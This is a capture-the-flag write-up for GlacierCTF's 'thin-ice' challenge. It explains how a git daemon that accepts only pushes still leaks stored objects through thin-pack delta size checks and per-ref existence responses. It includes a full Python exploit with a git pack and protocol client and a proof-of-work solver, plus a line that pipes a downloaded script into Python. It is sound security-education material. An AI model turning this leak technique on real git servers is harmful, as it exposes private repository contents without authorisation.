# [thin-ice](https://play.glacierctf.com/challenges#thin-ice-3)

The ice is thin - pack light.

## 1. Recon

Unpack the handout and read the two files that matter.

```bash
tar -xzf thin_ice.tar.gz
cd thin_ice
cat entrypoint.sh
cat Dockerfile
```

`entrypoint.sh` builds a bare repo and serves it:

```sh
repo_root=/srv/git
repo="$repo_root/shared.git"
# a single commit with fixed identity/date, one file flag.txt = the flag
printf '%s' "$(cat /flag.txt)" > "$worktree/flag.txt"
git -C "$worktree" commit --quiet -m 'test.'
git clone --quiet --bare "$worktree" "$repo"
# an update hook that rejects every push
printf '#!/bin/sh\nexit 1\n' > "$repo/hooks/update"
exec git daemon --reuseaddr --base-path="$repo_root" --strict-paths --export-all \
    --listen=0.0.0.0 --port=1337 \
    --enable=receive-pack \
    --disable=upload-pack \
    --disable=upload-archive \
    "$repo"
```

The important facts:

- `--disable=upload-pack` and `--disable=upload-archive` mean you cannot clone, fetch, or `ls-remote`. There is no normal read path.
- `--enable=receive-pack` means you can push.
- The `update` hook is `exit 1`, so every ref update is rejected.
- The commit is deterministic. Author, committer, date (`2004-10-04T00:00:00Z`), and message (`test.`) are fixed. Only the flag (and therefore the tree and commit hashes) vary.

## 2. The live wrapper

The public port 13372 is not the git daemon. It is a kctf proof-of-work gate in front of an on-demand spawner. Connecting shows:

```bash
== proof-of-work: enabled ==
please solve a pow first
    python3 <(curl -sSL https://goo.gle/kctf-pow) solve s.AERc.<...>
Solution?
```

You solve one PoW, press ENTER, and it boots a fresh instance and prints a direct URL with a 600 second lifetime:

```bash
[+] git://challs.glacierctf.com:13360/<id>--thin-ice/shared.git
[+] You have 600 seconds to solve it.
```

The git daemon on 13360 is not PoW gated. Pay the PoW once to spawn, then run the whole attack PoW free against that endpoint. Keep the control connection open so the instance stays up. The kctf PoW is a sloth VDF with modulus `2**1279-1`; difficulty here is 17500, roughly 10 seconds to solve with `gmpy2`.

```bash
sudo apt install -y python3-gmpy2
```

## 3. The vulnerability

`git receive-pack` processes a push in this order: read the packfile, unpack or index-pack its objects into the object store, then run the `update` hook per ref, then update refs. The objects are written and a per-ref connectivity check runs before the hook rejects the ref. So even though no ref ever changes and you cannot fetch, the server leaks information about objects during a push. Three primitives:

1. The receive-pack ref advertisement hands you the `refs/heads/main` commit SHA for free.
2. A thin-pack `REF_DELTA` can be delta-encoded against a base object that is already in the repo (you only send the base SHA, not its content). Two useful facts fall out of this:
   - The delta result inherits the base object's type.
   - git checks the delta's declared base size against the real base object size (strict equality). Wrong size gives `failed to apply delta`, right size proceeds. That is a size oracle.
3. Per-ref status is an existence oracle, and it batches. In one push you can send many ref-update commands. A command that points a ref at an object that exists returns `ng <ref> hook declined` (it got far enough to be rejected by the hook). A command that points at a missing object returns `ng <ref> missing necessary objects`. To test object X without git trying to parse X, reference X as a blob entry inside a valid probe tree, point a probe commit at that tree, and point the ref at the probe commit.

Putting it together to leak one byte at offset k of a known base object B (type t):

- Build a `REF_DELTA` against B that copies the single byte at offset k and appends a random nonce. The result is a new object whose SHA is `sha(t, copied_byte || nonce)`. Push it; it persists.
- In the same push, for each candidate value v (0..255, or a smaller alphabet), add a probe tree/commit whose blob entry is `sha(t, v || nonce)` and a ref pointing at it. Exactly one candidate, the real byte, matches the materialized object and comes back `hook declined`. The rest come back `missing necessary objects`.

One connection leaks every candidate for many offsets at once. The nonce per offset keeps the materialized SHAs unique so stale objects from earlier pushes cannot cause false positives.

## 4. The leak chain

You start knowing only the commit SHA, so walk commit to tree to blob.

- Commit object layout is `tree <40 hex>\nauthor ...\ncommitter ...\n\ntest.\n`. The tree SHA hex sits at offset 5 for 40 bytes. Leak those to get the tree SHA.
- Tree object layout is `100644 flag.txt\0<20 raw bytes>`. The blob SHA is the trailing 20 bytes (offset 16..35). Leak those to get the blob SHA.
- The blob is the flag. Find its length with the size oracle, then leak each byte (printable alphabet) to get the flag.

Two details that each break the attack if you get them wrong:

- Do not hardcode the commit size. A dev box with `commit.gpgsign=true` produces a 472 byte signed commit; the real challenge commit is unsigned and 166 bytes. Detect each base size with the size oracle (try the known value first, fall back to a scan).
- The live git validates tree objects on write and rejects a malformed one (`too-short tree object`), which aborts the whole unpack. A delta result inherits the base type, so copying one byte off the tree produces a malformed tree. Wrap the copied byte as the 20-byte SHA field of a valid `100644 a\0...` entry so the materialized tree is structurally valid. Commits and blobs are not validated this way, so leave them as raw copied-byte + nonce. You can confirm which forms git accepts locally with `git hash-object -t tree --stdin` (validates) versus `--literally` (bypasses).

## 5. Exploit

Save as `thin_ice_solve.py`.

```python
#!/usr/bin/env python3
# usage: python3 thin_ice_min.py host port
import os, re, sys, time, zlib, socket, struct, hashlib, base64, gmpy2
from concurrent.futures import ThreadPoolExecutor, as_completed

MOD = 2**1279 - 1
def pow_solve(ch):                                   # kctf sloth VDF
    _, d, x = ch.split('.')
    d = int.from_bytes(base64.b64decode(d), 'big')
    x = gmpy2.mpz(int.from_bytes(base64.b64decode(x), 'big')); e = (MOD + 1) // 4
    for _ in range(d): x = gmpy2.powmod(x, e, MOD).bit_flip(0)
    y = int(x); n = (y.bit_length() // 24) * 3 + 3
    return 's.' + base64.b64encode(y.to_bytes(n, 'big')).decode()

# --- git pack/delta encoders ---
def pkt(d): return b"%04x" % (len(d) + 4) + d
def ohdr(t, n):
    b = bytearray(); c = (t << 4) | (n & 15); n >>= 4
    while n: b.append(c | 128); c = n & 127; n >>= 7
    b.append(c); return bytes(b)
def dv(n):                                           # delta size varint
    b = bytearray()
    while True:
        c = n & 127; n >>= 7; b.append(c | 128 if n else c)
        if not n: return bytes(b)
def dcopy(off, sz):                                  # copy from base
    cmd = 128; o = bytearray([0])
    for i in range(4):
        if (off >> 8*i) & 255: cmd |= 1 << i; o.append((off >> 8*i) & 255)
    for i in range(3):
        if (sz >> 8*i) & 255: cmd |= 1 << (4+i); o.append((sz >> 8*i) & 255)
    o[0] = cmd; return bytes(o)
def dins(d): return bytes([len(d)]) + d              # insert literal (<128 bytes here)
def osha(t, c): return hashlib.sha1(t + b" %d\x00" % len(c) + c).hexdigest()
def build_pack(objs):
    b = bytearray(b"PACK" + struct.pack(">II", 2, len(objs)))
    for o in objs:
        if o[0] == 'f': b += ohdr(o[1], len(o[2])) + zlib.compress(o[2])
        else:                                        # ('d', base_sha, base_size, tgt_size, delta)
            d = dv(o[2]) + dv(o[3]) + o[4]
            b += ohdr(7, len(d)) + bytes.fromhex(o[1]) + zlib.compress(d)
    return bytes(b + hashlib.sha1(bytes(b)).digest())
def unpkt(r):                                         # concat pkt-line payloads (no sideband requested)
    out = []; i = 0
    while i + 4 <= len(r):
        n = int(r[i:i+4], 16)
        if n == 0: i += 4; continue
        out.append(r[i+4:i+n]); i += n
    return b"".join(out)

ZERO = '0' * 40
CAPS = b"report-status object-format=sha1"           # NO side-band -> plain pkt-line report
HOST = PORT = REPO = None
CTRL = []

def _push(cmd_lines, packb):
    s = socket.create_connection((HOST, PORT), 30); s.settimeout(30)
    s.sendall(pkt(b"git-receive-pack /" + REPO.encode() + b"\0host=" + HOST.encode() + b"\0"))
    buf = b""                                        # drain ref advertisement
    while True:
        while len(buf) < 4:
            c = s.recv(4096); buf += c
            if not c: break
        n = int(buf[:4], 16)
        if n == 0: buf = buf[4:]; break
        while len(buf) < n: buf += s.recv(4096)
        buf = buf[n:]
    b = bytearray()
    for i, cl in enumerate(cmd_lines): b += pkt(cl + (b"\0" + CAPS if i == 0 else b""))
    s.sendall(bytes(b) + b"0000" + packb)
    r = b""
    while True:
        c = s.recv(65536)
        if not c: break
        r += c
    s.close(); return unpkt(r)

def push(cmd_lines, packb, expect=None):             # retry truncated/dropped responses
    for a in range(7):
        try:
            t = _push(cmd_lines, packb)
            if b"unpack" not in t: raise IOError("trunc")
            if expect and t.count(b"ng refs/heads/") < expect: raise IOError("trunc2")
            return t
        except Exception: time.sleep(0.3 + 0.4*a)
    raise IOError("push failed")

def advertise():                                     # commit SHA; tolerate instance warm-up
    for i in range(40):
        try:
            s = socket.create_connection((HOST, PORT), 30); s.settimeout(30)
            s.sendall(pkt(b"git-receive-pack /" + REPO.encode() + b"\0host=" + HOST.encode() + b"\0"))
            d = b""
            while b"\n" not in d: d += s.recv(4096)
            s.close(); n = int(d[:4], 16); line = d[4:n]
            if line[:3] == b"ERR": raise IOError(line)
            return line.split(b" ", 1)[0].decode()
        except Exception:
            if i % 5 == 0: print("[*] waiting for git daemon...", flush=True)
            time.sleep(1)
    raise IOError("no advertisement")

def spawn(host, port):                               # one PoW -> ENTER -> parse git:// URL
    s = socket.create_connection((host, port), 30); s.settimeout(30); b = b""
    while b"Solution?" not in b: b += s.recv(4096)
    ch = re.search(rb'solve (s\.\S+)', b).group(1).decode()
    print("[*] solving PoW...", flush=True); t = time.time()
    s.sendall(pow_solve(ch).encode() + b"\n"); print("[*] PoW %.1fs" % (time.time()-t), flush=True)
    while b"start a new instance" not in b and b"git://" not in b: b += s.recv(4096)
    if b"git://" not in b: s.sendall(b"\n")
    while b"git://" not in b: b += s.recv(4096)
    m = re.search(rb'git://([^:/\s\x1b]+):(\d+)(/[^\s\x1b]+)', b)
    CTRL.append(s)                                   # keep control socket open (instance lifetime)
    return m.group(1).decode(), int(m.group(2)), m.group(3).decode().lstrip('/')

# --- oracle ---
# A REF_DELTA result inherits the base object's TYPE; the live git validates trees
# on write, so a tree result must be a valid 100644 entry (byte -> 20-byte sha field).
def wrap(t, v, n): return (b"100644 a\0" + bytes([v]) + n) if t == 'tree' else bytes([v]) + n
def materialize(base, t, bs, off, n):
    delta = (dins(b"100644 a\0") + dcopy(off, 1) + dins(n)) if t == 'tree' else (dcopy(off, 1) + dins(n))
    return ('d', base, bs, len(wrap(t, 0, n)), delta)
def probe(t, v, n):                                  # existence probe for candidate v (as a blob entry)
    cand = osha(t.encode(), wrap(t, v, n))
    td = b"100644 x\0" + bytes.fromhex(cand)
    cd = b"tree " + osha(b'tree', td).encode() + b"\nauthor x <x@x> 0 +0000\ncommitter x <x@x> 0 +0000\n\nm\n"
    return [('f', 2, td), ('f', 1, cd)], osha(b'commit', cd)

def _chunk(base, t, bs, offs, cands):
    tok = os.urandom(4).hex(); objs = []; cmds = []    # unique tok -> no ref-lock contention
    for off in offs:
        n = os.urandom(19 if t == 'tree' else 8); objs.append(materialize(base, t, bs, off, n))
        for v in cands:
            po, cs = probe(t, v, n); objs += po
            cmds.append(("%s %s refs/heads/%s_o%d_%02x" % (ZERO, cs, tok, off, v)).encode())
    rep = push(cmds, build_pack(objs), len(cmds))
    out = {}
    for m in re.finditer(rb'ng refs/heads/[0-9a-f]+_o(\d+)_([0-9a-f]{2}) hook declined', rep):
        out[int(m.group(1))] = int(m.group(2), 16)   # "hook declined" => object present => byte found
    return out
def _safe(*a):
    try: return _chunk(*a)
    except Exception: return {}
def leak(base, t, bs, offs, cands, jobs=4):
    offs = list(offs); per = max(1, 1200 // len(cands)); res = {}
    for _ in range(4):
        todo = [o for o in offs if o not in res]
        if not todo: break
        parts = [todo[i:i+per] for i in range(0, len(todo), per)]
        with ThreadPoolExecutor(jobs) as ex:
            for f in as_completed([ex.submit(_safe, base, t, bs, p, cands) for p in parts]): res.update(f.result())
    return res

def size(base, t, maxlen, hints=()):                 # base_size strict-equality -> size oracle
    def ok(s):
        try:
            ref = "refs/heads/z" + os.urandom(4).hex()
            return b"unpack ok" in push([("%s %s %s" % (ZERO, base, ref)).encode()],
                                        build_pack([materialize(base, t, s, 0, os.urandom(19 if t == 'tree' else 8))]))
        except Exception: return False
    for h in hints:
        if ok(h): return h
    with ThreadPoolExecutor(4) as ex:
        for s in range(1, maxlen + 1, 4):
            fu = {ex.submit(ok, x): x for x in range(s, min(s + 4, maxlen + 1))}
            hit = [fu[f] for f in as_completed(fu) if f.result()]
            if hit: return min(hit)
    return None

def main():
    global HOST, PORT, REPO
    HOST, PORT, REPO = spawn(sys.argv[1], int(sys.argv[2]))
    print("[+] git://%s:%d/%s" % (HOST, PORT, REPO), flush=True); time.sleep(2)
    commit = advertise(); print("[*] commit:", commit, flush=True)
    cs = size(commit, 'commit', 400, [166, 472]); print("[*] commit size:", cs, flush=True); assert cs
    r = leak(commit, 'commit', cs, range(5, 45), list(b"0123456789abcdef"))
    tree = ''.join(chr(r.get(o, 63)) for o in range(5, 45)); print("[*] tree:", tree, flush=True)
    assert re.fullmatch(r'[0-9a-f]{40}', tree)
    ts = size(tree, 'tree', 200, [36]); print("[*] tree size:", ts, flush=True); assert ts and ts >= 20
    r = leak(tree, 'tree', ts, range(ts - 20, ts), range(256))
    blob = ''.join('%02x' % r.get(o, 0) for o in range(ts - 20, ts)); print("[*] blob:", blob, flush=True)
    assert len(r) == 20
    bs = size(blob, 'blob', 96); print("[*] blob size:", bs, flush=True); assert bs
    r = leak(blob, 'blob', bs, range(bs), range(0x20, 0x7f))
    miss = [o for o in range(bs) if o not in r]
    if miss: r.update(leak(blob, 'blob', bs, miss, range(256)))
    print("\n[+] FLAG:", bytes(r.get(o, 63) for o in range(bs)).decode('latin1'), flush=True)

main()
```

## 6. Run

```bash
python3 thin_ice_solve.py challs.glacierctf.com 13372
```

Output:

```bash
[*] spawning instance via challs.glacierctf.com:13372 (gmpy2=True)
[*] solving PoW (~fast, gmpy2)...
[*] PoW solved in 10.7s
[+] instance: git://challs.glacierctf.com:13360/<id>--thin-ice/shared.git
[*] commit SHA : 2c7c30925427d63273b2fb14c7b81c6fe4197074
[*] commit size: 166
[*] tree SHA   : 6fe60ef3d25dd3e8bccec929a4b44297e80e41a0
[*] tree size  : 36
[*] blob SHA   : 5c5955cf03e044090e9db2f2280fe08acdb1c5e1
[*] blob size  : 27

[+] FLAG: gctf{*}
```
